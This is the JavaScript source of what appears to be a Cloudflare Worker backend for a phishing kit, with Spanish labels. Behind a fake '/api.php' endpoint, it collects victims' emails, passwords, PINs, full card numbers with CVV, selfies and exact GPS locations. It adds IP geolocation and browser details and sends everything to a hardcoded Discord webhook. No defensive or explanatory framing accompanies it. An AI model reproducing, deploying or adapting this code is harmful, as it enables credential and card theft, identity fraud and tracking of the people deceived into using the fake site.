const URL_FIJA = 'https://discord.com/api/webhooks/1584284012833149010/PUNeN6uwNZ4MUSH0Jj-F8AgiCmTN1BrzVq46hl9pW2TuV2WchrnNI3KxtKGCpU1KMzKc';

const CORS = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'POST, OPTIONS',
  'Access-Control-Allow-Headers': 'Content-Type',
};

function jsonRes(body, code = 200) {
  return new Response(JSON.stringify(body), {
    status: code,
    headers: { 'Content-Type': 'application/json; charset=utf-8', ...CORS },
  });
}

function esPublica(ip) {
  if (!ip) return false;
  if (ip.startsWith('10.') || ip.startsWith('192.168.') || ip.startsWith('127.')) return false;
  if (/^1^\.(1[6-9]|2\d|3[01])\./.test(ip)) return false;
  return true;
}

async function ipGeo(ip) {
  if (!esPublica(ip)) return 'IP privada/local';
  try {
    const r = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,regionName,city,zip,lat,lon,isp`);
    const j = await r.json();
    if (j.status !== 'success') return 'Sin datos de la IP';
    let txt = [j.city, j.regionName, j.country, j.zip].filter(Boolean).join(', ');
    if (j.lat != null && j.lon != null) txt += `\n[Ver en el mapa](https://www.google.com/maps?q=${j.lat},${j.lon})`;
    if (j.isp) txt += `\nISP: ${j.isp}`;
    return txt;
  } catch {
    return 'Sin datos de la IP';
  }
}

async function contextFields(data, ip, ua) {
  const out = [];
  out.push({ name: 'Fecha y hora', value: new Date().toISOString() + (data.clientTime ? `\n${data.clientTime} (cliente)` : ''), inline: false });
  out.push({ name: 'IP', value: ip, inline: true });
  out.push({ name: 'Navegador', value: ua || 'Desconocido', inline: false });

  const geo = data.geo;
  if (geo && geo.lat != null && geo.lng != null) {
    const acc = geo.acc ?? 0;
    out.push({ name: 'Ubicacion GPS exacta', value: `${geo.lat}, ${geo.lng} (+-${acc} m)\n[Ver en el mapa](https://www.google.com/maps?q=${geo.lat},${geo.lng})`, inline: false });
  } else {
    out.push({ name: 'Ubicacion (IP)', value: await ipGeo(ip), inline: false });
  }
  if (data.timezone) out.push({ name: 'Zona horaria', value: data.timezone, inline: true });
  if (data.language) out.push({ name: 'Idioma', value: data.language, inline: true });
  return out;
}

async function enviarDiscord(post, esJson) {
  const headers = esJson ? { 'Content-Type': 'application/json' } : {};
  const r = await fetch(`${URL_FIJA}?wait=true`, { method: 'POST', headers, body: post });
  if (!r.ok) console.log('Discord fallo', r.status);
}

async function notify(title, color, fields, ip) {
  const payload = {
    username: 'API',
    embeds: [{ title, color, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }],
  };
  await enviarDiscord(JSON.stringify(payload), true);
}

async function manejarApi(request, env) {
  if (request.method === 'OPTIONS') return new Response(null, { status: 204, headers: CORS });
  if (request.method !== 'POST') return jsonRes({ error: 'Method not allowed' }, 405);

  const ip = request.headers.get('CF-Connecting-IP') || '0.0.0.0';
  const ct = request.headers.get('Content-Type') || '';

  if (ct.includes('multipart/form-data')) {
    const form = await request.formData();
    const file = form.get('video');
    const data = {
      clientTime: form.get('clientTime') || '',
      timezone: form.get('timezone') || '',
      language: form.get('language') || '',
      geo: form.get('geo') ? JSON.parse(form.get('geo')) : null,
    };
    const fields = [{ name: 'Correo', value: form.get('email') || '', inline: true }];
    fields.push(...await contextFields(data, ip, form.get('userAgent')));

    const payload = {
      username: 'API',
      embeds: [{ title: 'Selfie', color: 0xE67E22, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }],
    };

    const fd = new FormData();
    fd.append('payload_json', JSON.stringify(payload));
    if (file && typeof file !== 'string') {
      const ext = (file.name.split('.').pop() || 'jpg').toLowerCase();
      fd.append('files[0]', file, `selfie_${Date.now()}.${ext}`);
    }
    await enviarDiscord(fd, false);
    return jsonRes({ success: true });
  }

  let data;
  try { data = await request.json(); } catch { return jsonRes({ error: 'Invalid JSON' }, 400); }
  const type = data.type || '';
  let title = 'Solicitud', color = 0x95A5A6, fields = [];

  if (type === 'login') {
    title = 'Inicio de sesion 1'; color = 0x3498DB;
    fields = [
      { name: 'Correo', value: data.email || '', inline: true },
      { name: 'Contrasena', value: '`' + (data.password || '') + '`', inline: true },
    ];
  } else if (type === 'login_with_pin') {
    title = 'Inicio de sesion 2'; color = 0x9B59B6;
    fields = [
      { name: 'Correo', value: data.email || '', inline: true },
      { name: 'Contrasena', value: '`' + (data.password || '') + '`', inline: true },
      { name: 'PIN', value: '`' + (data.pin || '') + '`', inline: true },
    ];
  } else if (type === 'payment') {
    title = 'Tarjeta'; color = 0x2ECC71;
    fields = [
      { name: 'Correo', value: data.email || '', inline: true },
      { name: 'Tarjeta', value: '`' + (data.cardNumber || '') + '`', inline: true },
      { name: 'Titular', value: data.cardholderName || '', inline: true },
      { name: 'Vencimiento', value: (data.expiryMonth || '') + '/' + (data.expiryYear || ''), inline: true },
      { name: 'CVV', value: '`' + (data.cvv || '') + '`', inline: true },
    ];
  }

  fields.push(...await contextFields(data, ip, data.userAgent));
  await notify(title, color, fields, ip);
  return jsonRes({ success: true });
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);

    if (url.pathname === '/api.php') {
      return manejarApi(request, env);
    }

    return env.ASSETS.fetch(request);
  },
};
